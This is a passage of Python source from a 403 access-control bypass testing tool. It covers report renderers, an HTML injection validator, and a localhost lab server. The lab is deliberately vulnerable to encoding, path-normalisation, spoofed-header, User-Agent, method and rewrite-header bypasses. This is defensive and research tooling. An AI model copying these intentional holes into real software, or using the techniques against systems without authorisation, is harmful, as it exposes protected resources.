        sprint("  Repro:       " + f.reproduction_curl)
        sprint("  Limitations: " + f.limitations)
    for n in report.notes:
        sprint(C.GREY + "note: " + n + C.RESET)
    sprint(_hr("="))


def render_research(report: TargetReport) -> None:
    """The 'brain' view: hypotheses, selected/skipped techniques + reasons."""
    sprint(_hr("="))
    sprint(C.MAGENTA + C.BOLD + "RESEARCH / BRAIN VIEW  -  " + C.RESET + report.target_url)
    if not report.eligible:
        sprint("  " + report.skip_reason)
        sprint(_hr("="))
        return
    sprint(C.BOLD + "Hypotheses (final confidence):" + C.RESET)
    for h in sorted(report.hypotheses, key=lambda h: h.confidence, reverse=True):
        sprint("  %-4s %.2f  %s" % (h.hid, h.confidence, h.statement))
        if h.rationale:
            sprint(C.GREY + "        reason: " + h.rationale + C.RESET)
    if report.selection:
        sprint("")
        sprint(C.GREEN + C.BOLD + "SELECTED techniques:" + C.RESET)
        for t, p, why in report.selection.selected:
            sprint("  %-10s pri=%.2f  %s" % (t.technique_id, p, why))
        sprint("")
        sprint(C.GREY + C.BOLD + "SKIPPED techniques:" + C.RESET)
        for t, why in report.selection.skipped:
            sprint(C.GREY + "  %-10s %s" % (t.technique_id, why) + C.RESET)
    sprint("")
    sprint(C.BOLD + "Transitions observed:" + C.RESET)
    counts: Dict[str, int] = {}
    for e in report.investigations:
        counts[e.get("state", "?")] = counts.get(e.get("state", "?"), 0) + 1
    for state, n in sorted(counts.items(), key=lambda x: -x[1]):
        sprint("  %-24s %d" % (state, n))
    # audit trail: show the probes that actually moved a hypothesis (genuine pre->post)
    moved = [a for a in report.audit if a.confidence_delta and a.confidence_delta != "no change"]
    if moved:
        sprint("")
        sprint(C.BOLD + "Audit trail (hypothesis-moving probes):" + C.RESET)
        for a in moved[:12]:
            sprint("  #%-3d %-9s %-28s %s" % (a.request_id, a.technique_id,
                                              a.mutation[:28], a.status_transition))
            sprint(C.GREY + "       %s | delta: %s" % (a.parent_hypothesis, a.confidence_delta) + C.RESET)
        if len(moved) > 12:
            sprint(C.GREY + "       ... %d more" % (len(moved) - 12) + C.RESET)
    sprint(_hr("="))


# ---- structured serialisation ------------------------------------------------
def report_to_dict(report: TargetReport) -> Dict[str, Any]:
    return {
        "target": report.target_url,
        "eligible": report.eligible,
        "skip_reason": report.skip_reason,
        "baseline": asdict(report.baseline) if report.baseline else None,
        "technology_signals": [asdict(s) for s in report.signals],
        "hypotheses": [asdict(h) for h in report.hypotheses],
        "selection": {
            "selected": [{"technique_id": t.technique_id, "priority": p, "rationale": w}
                         for t, p, w in (report.selection.selected if report.selection else [])],
            "skipped": [{"technique_id": t.technique_id, "reason": w}
                        for t, w in (report.selection.skipped if report.selection else [])],
        },
        "findings": [asdict(f) for f in report.findings],
        "requests_sent": report.requests_sent,
        "audit_trail": [asdict(a) for a in report.audit],
        "notes": report.notes,
    }


def to_json(reports: List[TargetReport]) -> str:
    payload = {
        "tool": __product__,
        "version": __version__,
        "generated": time.strftime("%Y-%m-%dT%H:%M:%SZ", time.gmtime()),
        "results": [report_to_dict(r) for r in reports],
    }
    return json.dumps(payload, indent=2, default=str)


def to_jsonl(reports: List[TargetReport]) -> str:
    lines = []
    for r in reports:
        for f in r.findings:
            lines.append(json.dumps(asdict(f), default=str))
        if not r.findings:
            lines.append(json.dumps({"target": r.target_url, "eligible": r.eligible,
                                     "skip_reason": r.skip_reason}, default=str))
    return "\n".join(lines)


def _transition_summary(report: TargetReport, top: int = 5) -> str:
    counts: Dict[str, int] = {}
    for e in report.investigations:
        counts[e.get("state", "?")] = counts.get(e.get("state", "?"), 0) + 1
    return "; ".join("%s x%d" % (k, v) for k, v in
                     sorted(counts.items(), key=lambda x: -x[1])[:top])


def to_csv(reports: List[TargetReport]) -> str:
    buf = io.StringIO()
    w = csv.writer(buf)
    w.writerow(["finding_id", "target", "eligible", "state", "severity", "confidence",
                "family", "technique_id", "mutation", "semantic_label", "response_status",
                "minimal_condition", "required_condition", "root_cause", "requests", "detail"])
    for r in reports:
        base = r.baseline.status if r.baseline else ""
        if not r.findings:
            if not r.eligible:
                state, detail = "SKIPPED", (r.skip_reason or "not eligible for 403 investigation")
            else:
                state = "NO_BYPASS_FOUND"
                detail = ("consistent 403 baseline investigated; no access-control bypass "
                          "confirmed. transitions: " + (_transition_summary(r) or "none"))
            w.writerow(["", r.target_url, r.eligible, state, "", "", "", "", "", "",
                        base, "", "", "", r.requests_sent, detail])
            continue
        for f in r.findings:
            detail = f.reason
            if f.variants:
                detail += " | variants: " + ", ".join(f.variants[:4])
            w.writerow([f.finding_id, f.target, r.eligible, f.state, f.severity, f.confidence,
                        f.family, f.technique_id, f.mutation, f.semantic_label, f.response_status,
                        f.minimal_condition, f.required_condition, f.root_cause,
                        r.requests_sent, detail])
    return buf.getvalue()


def to_investigation_csv(reports: List[TargetReport]) -> str:
    """Full per-probe log: every technique/mutation and its observed transition.
    This is the CSV to use when you want to see *everything the engine did*, not just
    the final findings."""
    buf = io.StringIO()
    w = csv.writer(buf)
    w.writerow(["target", "eligible", "technique_id", "family", "mutation",
                "transition", "state", "semantic_label", "reason"])
    for r in reports:
        if not r.investigations:
            w.writerow([r.target_url, r.eligible, "", "", "", "", "SKIPPED" if not r.eligible
                        else "NO_PROBES", "", r.skip_reason])
            continue
        for e in r.investigations:
            w.writerow([r.target_url, r.eligible, e.get("technique", ""), e.get("family", ""),
                        e.get("mutation", ""), e.get("transition", ""), e.get("state", ""),
                        e.get("label", ""), e.get("reason", "")])
    return buf.getvalue()


def to_markdown(reports: List[TargetReport]) -> str:
    out: List[str] = []
    out.append("# 403-Gone report")
    out.append("")
    out.append("_Generated " + time.strftime("%Y-%m-%d %H:%M:%SZ", time.gmtime())
               + " by " + __product__ + " v" + __version__ + "._")
    out.append("")
    for r in reports:
        out.append("## " + r.target_url)
        if not r.eligible:
            out.append("")
            out.append("**Eligibility:** " + r.skip_reason)
            out.append("")
            continue
        b = r.baseline
        out.append("")
        out.append("- **Baseline:** %d %s, %s, %dB" % (b.status, b.reason or "",
                                                        b.content_type or "-", b.body_length))
        out.append("- **Technology:** " + (", ".join(s.name + " (" + s.confidence + ")"
                                                      for s in r.signals) or "UNKNOWN"))
        out.append("- **Requests sent:** " + str(r.requests_sent))
        out.append("")
        actionable = [f for f in r.findings if f.state in
                      (STATE_CONFIRMED, STATE_LIKELY, STATE_METHOD_EVIDENCE, STATE_TENTATIVE)]
        if not actionable:
            out.append("_No confirmed or likely access-control bypass found._")
            out.append("")
            continue
        for f in actionable:
            out.append("### " + f.finding_id + " - " + f.technique_name)
            out.append("")
            out.append("| Field | Value |")
            out.append("|---|---|")
            out.append("| State | " + f.state + " |")
            out.append("| Severity | " + f.severity + " |")
            out.append("| Confidence | " + f.confidence + " |")
            out.append("| Root cause | " + f.root_cause + " |")
            out.append("| Semantic label | " + (f.semantic_label or "-") + " |")
            out.append("| Mutation | `" + f.mutation + "` |")
            out.append("| Transition | 403 -> " + str(f.response_status) + " |")
            out.append("| Minimal condition | " + (f.minimal_condition or "single mutation") + " |")
            if f.required_condition:
                out.append("| Required condition | " + f.required_condition + " |")
            replay = "/".join(str(x["status"]) for x in f.replay_results) or "-"
            stable = all(x.get("stable") for x in f.replay_results) if f.replay_results else False
            out.append("| Replay | " + replay + (" (stable)" if stable else " (unstable)" if f.replay_results else "") + " |")
            out.append("| Response timing | " + str(f.response_timing_ms) + " ms |")
            out.append("")
            if f.ablation_results:
                out.append("**Causality (ablation):**")
                out.append("")
                for c in f.ablation_results:
                    out.append("- `%s` -> %s" % (c.get("component"), c.get("classification")))
                out.append("")
            out.append("**Hypothesis before -> after:** " + (f.hypothesis_before or "-")
                       + "  =>  " + (f.hypothesis_after or "-"))
            out.append("")
            out.append("**Why it matters:** " + f.why_it_matters)
            out.append("")
            out.append("**Reproduction:**")
            out.append("")
            out.append("```bash")
            out.append(f.reproduction_curl)
            out.append("```")
            out.append("")
            out.append("**Limitations:** " + f.limitations)
            out.append("")
            if f.research_sources:
                out.append("**Research references:** " + "; ".join(f.research_sources))
                out.append("")
    return "\n".join(out)


# =============================================================================
# SECTION 23b. HTML report (self-contained, no external deps, injection-safe)
# =============================================================================
_HTML_CSS = """
:root{--bg:#0d1117;--panel:#161b22;--panel2:#1c2330;--border:#30363d;--fg:#e6edf3;
--muted:#8b949e;--accent:#58a6ff;--mag:#d2a8ff;--cyan:#39c5cf;
--red:#f85149;--orange:#db6d28;--yellow:#d29922;--green:#3fb950;--blue:#388bfd;--grey:#6e7681;}
*{box-sizing:border-box}
body{margin:0;background:var(--bg);color:var(--fg);
font:14px/1.5 -apple-system,BlinkMacSystemFont,"Segoe UI",Roboto,Helvetica,Arial,sans-serif;}
a{color:var(--accent)}
.wrap{max-width:1100px;margin:0 auto;padding:24px 16px 64px}
.logo{font-family:ui-monospace,SFMono-Regular,Consolas,monospace;white-space:pre;color:var(--cyan);
font-size:12px;line-height:1.1;margin:0 0 4px}
.sub{color:var(--muted);font-size:12px;margin:0 0 18px}
.notice{border:1px solid var(--yellow);border-radius:8px;padding:10px 14px;margin:0 0 22px;
color:var(--yellow);background:rgba(210,153,34,.06);font-size:12.5px}
h2.target{font-size:18px;margin:26px 0 8px;word-break:break-all;border-bottom:1px solid var(--border);
padding-bottom:8px}
.grid{display:grid;grid-template-columns:repeat(auto-fit,minmax(150px,1fr));gap:10px;margin:10px 0 18px}
.stat{background:var(--panel);border:1px solid var(--border);border-radius:8px;padding:10px 12px}
.stat .k{color:var(--muted);font-size:11px;text-transform:uppercase;letter-spacing:.04em}
.stat .v{font-size:15px;margin-top:3px;word-break:break-word}
.panel{background:var(--panel);border:1px solid var(--border);border-radius:10px;padding:14px 16px;margin:14px 0}
.panel h3{margin:0 0 10px;font-size:14px;color:var(--mag);letter-spacing:.02em}
.badge{display:inline-block;padding:2px 9px;border-radius:999px;font-size:11px;font-weight:700;
letter-spacing:.03em;border:1px solid transparent;white-space:nowrap}
.b-CONFIRMED_BYPASS{background:rgba(248,81,73,.14);color:var(--red);border-color:var(--red)}
.b-LIKELY_BYPASS{background:rgba(248,81,73,.10);color:var(--red);border-color:rgba(248,81,73,.5)}
.b-METHOD_BEHAVIOUR_EVIDENCE{background:rgba(210,168,255,.12);color:var(--mag);border-color:var(--mag)}
.b-TENTATIVE{background:rgba(210,153,34,.12);color:var(--yellow);border-color:var(--yellow)}
.sev-Critical{background:rgba(248,81,73,.18);color:#ff7b72;border-color:var(--red)}
.sev-High{background:rgba(219,109,40,.14);color:var(--orange);border-color:var(--orange)}
.sev-Medium{background:rgba(210,153,34,.14);color:var(--yellow);border-color:var(--yellow)}
.sev-Low{background:rgba(57,197,207,.12);color:var(--cyan);border-color:var(--cyan)}
.sev-Informational{background:rgba(110,118,129,.14);color:var(--grey);border-color:var(--grey)}
.finding{background:var(--panel);border:1px solid var(--border);border-left:4px solid var(--red);
border-radius:10px;padding:16px;margin:14px 0}
.finding.tent{border-left-color:var(--yellow)}
.finding.method{border-left-color:var(--mag)}
.finding .fh{display:flex;flex-wrap:wrap;gap:8px;align-items:center;margin-bottom:10px}
.finding .fid{font-family:ui-monospace,monospace;color:var(--muted);font-size:12px}
.finding .ftitle{font-size:15px;font-weight:600}
table{width:100%;border-collapse:collapse;font-size:12.5px;margin:6px 0}
th,td{text-align:left;padding:6px 8px;border-bottom:1px solid var(--border);vertical-align:top}
th{color:var(--muted);font-weight:600;white-space:nowrap;width:168px}
td code,code.inline{font-family:ui-monospace,monospace;background:var(--panel2);padding:1px 5px;border-radius:5px;
font-size:12px;word-break:break-all}
pre{background:#0a0e14;border:1px solid var(--border);border-radius:8px;padding:12px;overflow:auto;
font-family:ui-monospace,monospace;font-size:12px;color:#c9d1d9;white-space:pre-wrap;word-break:break-all}
.why{color:var(--fg);background:var(--panel2);border-radius:8px;padding:10px 12px;margin:8px 0}
.lim{color:var(--muted);font-size:12px;margin-top:8px}
.tx{font-family:ui-monospace,monospace;font-size:12px}
.tx-NO_CHANGE,.tx-PARSER_VARIATION,.tx-ROUTING_VARIATION{color:var(--grey)}
.tx-INTERESTING{color:var(--yellow)}
.tx-FALSE_POSITIVE{color:var(--grey)}
.tx-CONFIRMED_BYPASS,.tx-LIKELY_BYPASS{color:var(--red)}
details{margin:12px 0;border:1px solid var(--border);border-radius:8px;background:var(--panel)}
summary{cursor:pointer;padding:10px 14px;color:var(--accent);font-weight:600;font-size:13px}
details[open] summary{border-bottom:1px solid var(--border)}
.log-wrap{max-height:460px;overflow:auto;padding:0 14px 10px}
.hyp{font-size:12.5px;margin:4px 0}
.hyp .hid{color:var(--cyan);font-family:ui-monospace,monospace}
.conf{color:var(--muted)}
.none{color:var(--green);padding:10px 0}
.skip{color:var(--yellow);padding:10px 0}
.foot{color:var(--grey);font-size:11px;margin-top:40px;border-top:1px solid var(--border);padding-top:14px}
"""

_HTML_LOGO = r"""  _  _    ___ _____        ___
 | || |  / _ \___ /  ___  / _ \ ___  _ __   ___
 | || |_| | | ||_ \ |___|| | | / _ \| '_ \ / _ \
 |__   _| |_| |__) |     | |_| | (_) | | | |  __/
    |_|  \___/____/       \___/ \___/|_| |_|\___|"""


def _he(x: Any) -> str:
    """Escape any value for safe HTML text/attribute context (response-derived content
    such as titles, server banners and headers is attacker-influenced)."""
    return _html.escape("" if x is None else str(x), quote=True)


def _html_badge_state(state: str) -> str:
    return '<span class="badge b-%s">%s</span>' % (_he(state), _he(state))


def _html_badge_sev(sev: str) -> str:
    return '<span class="badge sev-%s">%s</span>' % (_he(sev), _he(sev))


def _html_finding(f: Evidence) -> str:
    cls = "finding"
    if f.state == STATE_TENTATIVE:
        cls += " tent"
    elif f.state == STATE_METHOD_EVIDENCE:
        cls += " method"
    rows: List[str] = []

    def row(k: str, v: str, raw: bool = False) -> None:
        rows.append("<tr><th>%s</th><td>%s</td></tr>" % (_he(k), v if raw else _he(v)))

    row("State", _html_badge_state(f.state), raw=True)
    row("Severity", _html_badge_sev(f.severity), raw=True)
    row("Confidence", f.confidence)
    row("Root cause", f.root_cause)
    row("Semantic label", f.semantic_label or "-")
    row("Technique", f.technique_name + " (" + f.technique_id + ")")
    row("Mutation", "<code>" + _he(f.mutation) + "</code>", raw=True)
    row("Transition", "403 -> " + str(f.response_status) + "  ("
        + _he(f.content_type or "-") + ", " + str(f.response_length) + "B)")
    row("Minimal condition", f.minimal_condition or "single mutation")
    if f.required_condition:
        row("Required condition", f.required_condition)
    if f.replay_results:
        rs = "/".join(str(x.get("status")) for x in f.replay_results)
        stable = all(x.get("stable") for x in f.replay_results)
        row("Replay", rs + (" (stable)" if stable else " (UNSTABLE)"))
    row("Response timing", str(f.response_timing_ms) + " ms")
    row("Hypotheses before -> after", _he(f.hypothesis_before or "-")
        + "  =&gt;  " + _he(f.hypothesis_after or "-"), raw=True)
    if f.false_positive_checks:
        row("False-positive checks", "; ".join(f.false_positive_checks[:5]))
    if f.variants:
        row("Variants", ", ".join(f.variants[:10]))

    parts: List[str] = []
    parts.append('<div class="%s">' % cls)
    parts.append('<div class="fh">')
    parts.append('<span class="fid">%s</span>' % _he(f.finding_id))
    parts.append(_html_badge_state(f.state))
    parts.append(_html_badge_sev(f.severity))
    parts.append('<span class="ftitle">%s</span>' % _he(f.technique_name))
    parts.append('</div>')
    parts.append("<table>" + "".join(rows) + "</table>")
    if f.ablation_results:
        abl = "".join("<tr><td><code>%s</code></td><td>%s</td></tr>"
                      % (_he(c.get("component")), _he(c.get("classification")))
                      for c in f.ablation_results)
        parts.append("<h4 style='margin:10px 0 4px;color:var(--muted)'>Causality (ablation)</h4>")
        parts.append("<table>%s</table>" % abl)
    if f.why_it_matters:
        parts.append('<div class="why"><strong>Why it matters:</strong> %s</div>' % _he(f.why_it_matters))
    if f.reproduction_curl:
        parts.append("<h4 style='margin:10px 0 4px;color:var(--muted)'>Reproduction (read-only)</h4>")
        parts.append("<pre>%s</pre>" % _he(f.reproduction_curl))
    if f.safe_poc_raw:
        parts.append("<details><summary>Safe raw-HTTP PoC</summary><div class='log-wrap'>"
                     "<pre>%s</pre></div></details>" % _he(f.safe_poc_raw))
    if f.research_sources:
        parts.append('<div class="lim"><strong>Research:</strong> %s</div>'
                     % _he("; ".join(f.research_sources)))
    if f.limitations:
        parts.append('<div class="lim"><strong>Limitations:</strong> %s</div>' % _he(f.limitations))
    parts.append('</div>')
    return "".join(parts)


def _html_target(r: TargetReport) -> str:
    p: List[str] = []
    p.append('<h2 class="target">%s</h2>' % _he(r.target_url))
    if not r.eligible:
        p.append('<div class="skip"><strong>Eligibility:</strong> %s</div>' % _he(r.skip_reason))
        # still surface what was probed, if anything
        if r.investigations:
            p.append(_html_log_section(r))
        return "".join(p)
    b = r.baseline
    tech = ", ".join(s.name + " (" + s.confidence + ")" for s in r.signals) or "UNKNOWN"
    actionable = [f for f in r.findings if f.state in
                  (STATE_CONFIRMED, STATE_LIKELY, STATE_METHOD_EVIDENCE, STATE_TENTATIVE)]
    p.append('<div class="grid">')
    p.append('<div class="stat"><div class="k">Baseline</div><div class="v">%s %s</div></div>'
             % (b.status if b else "-", _he((b.reason if b else "") or "")))
    p.append('<div class="stat"><div class="k">Baseline size</div><div class="v">%sB · %s</div></div>'
             % (b.body_length if b else 0, _he((b.content_type if b else "-") or "-")))
    p.append('<div class="stat"><div class="k">Requests</div><div class="v">%d</div></div>' % r.requests_sent)
    p.append('<div class="stat"><div class="k">Findings</div><div class="v">%d</div></div>' % len(actionable))
    p.append('</div>')
    p.append('<div class="stat" style="margin:0 0 14px"><div class="k">Technology</div>'
             '<div class="v">%s</div></div>' % _he(tech))
    # brain
    if r.hypotheses or (r.selection and r.selection.selected):
        p.append('<div class="panel"><h3>BRAIN - hypotheses &amp; technique selection</h3>')
        for h in sorted(r.hypotheses, key=lambda h: h.confidence, reverse=True)[:6]:
            p.append('<div class="hyp"><span class="hid">%s</span> '
                     '<span class="conf">%.2f</span> %s</div>'
                     % (_he(h.hid), h.confidence, _he(h.statement)))
        if r.selection:
            sel = ", ".join("%s(%.2f)" % (_he(t.technique_id), pr)
                            for t, pr, _ in r.selection.selected[:10])
            p.append('<div class="hyp" style="margin-top:8px"><strong>Selected:</strong> %s</div>' % sel)
            if r.selection.skipped:
                sk = "; ".join("%s: %s" % (_he(t.technique_id), _he(why))
                               for t, why in r.selection.skipped[:8])
                p.append('<div class="hyp conf"><strong>Skipped:</strong> %s</div>' % sk)
        p.append('</div>')
    # findings
    if actionable:
        p.append('<div class="panel"><h3>FINDINGS (clustered by root cause)</h3>')
        for f in actionable:
            p.append(_html_finding(f))
        p.append('</div>')
    else:
        counts: Dict[str, int] = {}
        for e in r.investigations:
            counts[e.get("state", "?")] = counts.get(e.get("state", "?"), 0) + 1
        top = ", ".join("%s &times;%d" % (_he(k), v) for k, v in
                        sorted(counts.items(), key=lambda x: -x[1])[:6]) or "none"
        p.append('<div class="none">No access-control bypass confirmed. '
                 'Transitions observed: %s</div>' % top)
    for n in r.notes:
        p.append('<div class="lim">note: %s</div>' % _he(n))
    if r.investigations:
        p.append(_html_log_section(r))
    return "".join(p)


def _html_log_section(r: TargetReport) -> str:
    rows = []
    for e in r.investigations:
        st = e.get("state", "")
        rows.append("<tr><td><code>%s</code></td><td>%s</td><td class='tx tx-%s'>%s</td>"
                    "<td class='tx tx-%s'>%s</td><td>%s</td></tr>"
                    % (_he(e.get("technique", "")), _he(e.get("mutation", "")),
                       _he(st), _he(e.get("transition", "")), _he(st), _he(st),
                       _he(e.get("label", ""))))
    return ('<details><summary>Full investigation log (%d probes)</summary>'
            '<div class="log-wrap"><table>'
            '<tr><th>Technique</th><th>Mutation</th><th>Transition</th><th>State</th><th>Label</th></tr>'
            '%s</table></div></details>' % (len(r.investigations), "".join(rows)))


def to_html(reports: List[TargetReport]) -> str:
    gen = time.strftime("%Y-%m-%d %H:%M:%SZ", time.gmtime())
    body = "".join(_html_target(r) for r in reports)
    return (
        "<!doctype html>\n<html lang=\"en\">\n<head>\n"
        "<meta charset=\"utf-8\">\n"
        "<meta name=\"viewport\" content=\"width=device-width, initial-scale=1\">\n"
        "<title>" + _he(__product__) + " report</title>\n"
        "<style>" + _HTML_CSS + "</style>\n</head>\n<body>\n<div class=\"wrap\">\n"
        "<pre class=\"logo\">" + _he(_HTML_LOGO) + "</pre>\n"
        "<p class=\"sub\">" + _he(__product__) + " v" + _he(__version__)
        + " &middot; Deep 403 Investigation &amp; Validation Engine &middot; generated "
        + _he(gen) + "</p>\n"
        "<div class=\"notice\"><strong>Authorized use only.</strong> Read-oriented "
        "access-control research output. Findings cap at access to the returned "
        "representation; no privileged or state-changing action was performed.</div>\n"
        + body +
        "\n<div class=\"foot\">Generated by " + _he(__product__) + " v" + _he(__version__)
        + " - single-file, stdlib-core. Confidence and severity are independent; "
        "status codes alone never determine a finding.</div>\n"
        "</div>\n</body>\n</html>\n"
    )


class _HTMLWellFormed(_HTMLParserBase):
    """Strict stack-based well-formedness + attribute-level injection check.

    Injection is judged from PARSED tags/attributes (not raw substrings), so escaped
    response content that merely contains the words 'javascript:' or 'onerror=' as inert
    text is correctly treated as safe, while a real active tag/attribute is flagged."""
    VOID = {"area", "base", "br", "col", "embed", "hr", "img", "input", "link",
            "meta", "param", "source", "track", "wbr"}
    FORBIDDEN_TAGS = {"script", "iframe", "object", "embed", "applet", "base", "form"}

    def __init__(self) -> None:
        super().__init__(convert_charrefs=True)
        self.stack: List[str] = []
        self.errors: List[str] = []
        self.injection: List[str] = []
        self.tags_seen = 0

    def _check_attrs(self, tag: str, attrs: Any) -> None:
        for name, value in attrs or []:
            n = (name or "").lower()
            v = (value or "")
            if n.startswith("on"):
                self.injection.append("event-handler attr %s on <%s>" % (n, tag))
            if v.strip().lower().replace("\t", "").startswith("javascript:"):
                self.injection.append("javascript: URL in %s of <%s>" % (n, tag))

    def handle_starttag(self, tag: str, attrs: Any) -> None:
        self.tags_seen += 1
        if tag in self.FORBIDDEN_TAGS:
            self.injection.append("active/forbidden tag <%s>" % tag)
        self._check_attrs(tag, attrs)
        if tag not in self.VOID:
            self.stack.append(tag)

    def handle_startendtag(self, tag: str, attrs: Any) -> None:
        self.tags_seen += 1
        if tag in self.FORBIDDEN_TAGS:
            self.injection.append("active/forbidden tag <%s/>" % tag)
        self._check_attrs(tag, attrs)

    def handle_endtag(self, tag: str) -> None:
        if tag in self.VOID:
            return
        if not self.stack:
            self.errors.append("stray </%s>" % tag)
            return
        if self.stack[-1] == tag:
            self.stack.pop()
        else:
            self.errors.append("mismatched </%s> (expected </%s>)" % (tag, self.stack[-1]))


def validate_html(doc: str) -> Tuple[bool, List[str]]:
    """Strong, dependency-free validation of a generated HTML report:
      * parses without raising,
      * every non-void tag is strictly balanced (LIFO),
      * declares doctype + charset + title + closing </html>,
      * carries NO active markup: no <script>/<iframe>/<object>/<embed>/<form> tags,
        no on* event-handler attributes, no javascript: URLs -- judged from the parse
        tree so response-derived content cannot inject executable markup."""
    errors: List[str] = []
    low = doc.lower()
    if not low.lstrip().startswith("<!doctype html>"):
        errors.append("missing <!doctype html>")
    for needle in ("<meta charset", "<title>", "</html>"):
        if needle not in low:
            errors.append("missing " + needle)
    parser = _HTMLWellFormed()
    try:
        parser.feed(doc)
        parser.close()
    except Exception as e:  # pragma: no cover - defensive
        errors.append("parse error: " + str(e))
    errors.extend(parser.errors)
    if parser.stack:
        errors.append("unclosed tags: " + ",".join(parser.stack[:8]))
    errors.extend(parser.injection)
    return (len(errors) == 0, errors)


# =============================================================================
# SECTION 24. Lab harness (in-process vulnerable app; localhost only)
# =============================================================================
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer  # noqa: E402

_HOMEPAGE = b"<html><head><title>Example Home</title></head><body>Welcome to the public homepage. Nothing secret here.</body></html>"
_NOTFOUND = b"<html><head><title>404 Not Found</title></head><body>The requested resource was not found on this server.</body></html>"
_FORBIDDEN = b"<html><head><title>403 Forbidden</title></head><body>Access denied by security policy. You are not authorized.</body></html>"
_SPA_SHELL = b"<html><head><title>App</title></head><body><div id=\"root\"></div><script src=\"/app.js\"></script></body></html>"
_WAF_DENY = b"<html><head><title>Attention Required</title></head><body>The request was blocked by the security policy (request blocked). Ray ID: 7a1b2c3d.</body></html>"


def _secret_body(scn: str) -> bytes:
    return ("<html><head><title>SECRET AREA - " + scn + "</title></head><body>"
            "TOP SECRET administrative content for scenario " + scn + ". "
            "api_key=REDACTED_IN_LAB internal data rows here.</body></html>").encode()


def _collapse(path: str) -> str:
    # collapse multiple slashes, resolve ./ and ../ segments
    path = re.sub(r"/{2,}", "/", path)
    out: List[str] = []
    for seg in path.split("/"):
        if seg == "." or seg == "":
            continue
        if seg == "..":
            if out:
                out.pop()
            continue
        out.append(seg)
    return "/" + "/".join(out)


def _strip_params(path: str) -> str:
    segs = path.split("/")
    segs = [s.split(";", 1)[0] for s in segs]
    return "/".join(segs)


def _sdecode(path: str) -> str:
    return urllib.parse.unquote(path)


class _LabHandler(BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"
    _unstable_counter: Dict[str, int] = {}
    _counter_lock = threading.Lock()

    def log_message(self, *args: Any) -> None:  # silence
        return

    def _send(self, status: int, body: bytes, ctype: str = "text/html",
              extra: Optional[List[Tuple[str, str]]] = None, send_body: bool = True) -> None:
        self.send_response(status)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Server", "403gone-lab/1.0")
        for k, v in (extra or []):
            self.send_header(k, v)
        self.end_headers()
        if send_body and self.command != "HEAD":
            try:
                self.wfile.write(body)
            except Exception:
                pass

    # ---- the combined frontend+backend model ---------------------------------
    def _backend_serve(self, path: str) -> Tuple[int, bytes, List[Tuple[str, str]]]:
        """Backend has NO access control; it just serves resources by normalized path."""
        norm = _collapse(_strip_params(path))
        if norm == "/":
            return 200, _HOMEPAGE, []
        m = re.match(r"^/([a-z0-9]+)/secret$", norm, re.IGNORECASE)
        if m:
            return 200, _secret_body(m.group(1).lower()), []
        return 404, _NOTFOUND, []

    def _decide(self) -> Tuple[int, bytes, List[Tuple[str, str]], bool]:
        raw = self.path
        path = raw.split("?", 1)[0].split("#", 1)[0]
        method = self.command
        version = self.request_version
        h = self.headers

        # ---- URL-rewrite headers: ONLY the orig/rewrite scenarios' backend honours them
        # (frontend filters only the visible URL). Other scenarios ignore the header.
        override = h.get("X-Original-URL") or h.get("X-Rewrite-URL")
        if override:
            opath = override.split("?", 1)[0]
            om = re.match(r"^/([a-z0-9]+)/", opath)
            oscn = om.group(1).lower() if om else ""
            if oscn in ("orig", "rewrite"):
                st, body, extra = self._backend_serve(opath)
                return st, body, extra, False
            # header not honoured here -> fall through to normal routing of the visible path

        literal = path
        norm = _collapse(path)
        sdec = _collapse(_sdecode(path))
        ddec = _collapse(_sdecode(_sdecode(path)))
        strip = _collapse(_strip_params(path))

        def frontend_blocks(scn: str, extra_norm: Optional[str] = None) -> bool:
            target = "/" + scn + "/secret"
            # frontend matches ONLY the literal canonical representation
            return literal == target

        # route by scenario prefix
        m = re.match(r"^/([a-z0-9]+)/", path)
        scn = m.group(1).lower() if m else ""
        root = path == "/"
        if root:
            return 200, _HOMEPAGE, [], False

        target = "/" + scn + "/secret"

        # scenario-specific combined logic
        if scn == "case":
            if literal == target:
                return 403, _FORBIDDEN, [], False
            if norm.lower() == target.lower():
                return 200, _secret_body(scn), [], False
            return 404, _NOTFOUND, [], False
        if scn == "enc":
            if literal == target:
                return 403, _FORBIDDEN, [], False
            if sdec == target:
                return 200, _secret_body(scn), [], False
            return 404, _NOTFOUND, [], False
        if scn == "dblenc":
            if literal == target or sdec == target:
                return 403, _FORBIDDEN, [], False
            if ddec == target:
                return 200, _secret_body(scn), [], False
            return 404, _NOTFOUND, [], False
        if scn == "slash":
            if literal == target:
                return 403, _FORBIDDEN, [], False
            if norm == target:
                return 200, _secret_body(scn), [], False
            return 404, _NOTFOUND, [], False
        if scn == "semi":
            if literal == target:
                return 403, _FORBIDDEN, [], False
            if strip == target:
                return 200, _secret_body(scn), [], False
            return 404, _NOTFOUND, [], False
        if scn == "ip":
            if literal == target:
                trusted = False
                for hdr in IP_HEADERS:
                    val = h.get(hdr, "")
                    if "127.0.0.1" in val:
                        trusted = True
                if trusted:
                    return 200, _secret_body(scn), [], False
                return 403, _FORBIDDEN, [], False
            return 404, _NOTFOUND, [], False
        if scn == "origin":
            if literal == target:
                org = h.get("Origin", "")
                if org in ("http://localhost", "http://127.0.0.1", "https://127.0.0.1"):
                    return 200, _secret_body(scn), [("Access-Control-Allow-Origin", org)], False
                return 403, _FORBIDDEN, [("Access-Control-Allow-Origin", org)] if org else [], False
            return 404, _NOTFOUND, [], False
        if scn == "referer":
            if literal == target:
                ref = h.get("Referer", "")
                if "/referer/secret" in ref:
                    return 200, _secret_body(scn), [], False
                return 403, _FORBIDDEN, [], False
            return 404, _NOTFOUND, [], False
        if scn == "ua":
            if literal == target:
                ua = h.get("User-Agent", "")
                if "Googlebot" in ua:
                    return 200, _secret_body(scn), [], False
                return 403, _FORBIDDEN, [], False
            return 404, _NOTFOUND, [], False
        if scn == "method":
            if literal == target:
                if method == "POST":
                    return 200, _secret_body(scn), [], False
                if method in ("GET", "HEAD", "OPTIONS", "TRACE"):
                    return 403, _FORBIDDEN, [("Allow", "GET, POST, OPTIONS")], False
                return 405, _NOTFOUND, [("Allow", "GET, POST, OPTIONS")], False
            return 404, _NOTFOUND, [], False
        if scn == "version":
            if literal == target:
                if version == "HTTP/1.0":
                    return 200, _secret_body(scn), [], False
                return 403, _FORBIDDEN, [], False
            return 404, _NOTFOUND, [], False
        if scn in ("orig", "rewrite"):
            # canonical path is blocked by frontend; only the rewrite header bypasses
            if literal == target:
                return 403, _FORBIDDEN, [], False
